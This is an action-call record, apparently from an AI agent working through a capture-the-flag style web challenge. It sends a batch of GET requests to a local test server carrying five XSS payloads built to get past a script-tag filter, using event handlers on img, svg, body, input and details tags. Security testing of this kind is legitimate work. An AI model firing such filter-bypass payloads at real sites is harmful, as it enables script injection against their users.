# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 测试绕过script标签过滤的XSS payload变体","directly_call_identifier":"xss_bypass_script_filter","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32811","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"flag","max-body-size":4096,"method":"GET","paths":"/page?name=\u003cimg src=x onerror=alert('XSS')\u003e\n/page?name=\u003csvg/onload=alert('XSS')\u003e\n/page?name=\u003cbody onload=alert('XSS')\u003e\n/page?name=\u003cinput onfocus=alert('XSS') autofocus\u003e\n/page?name=\u003cdetails open ontoggle=alert('XSS')\u003e","redirect-times":3,"timeout":10}}
```

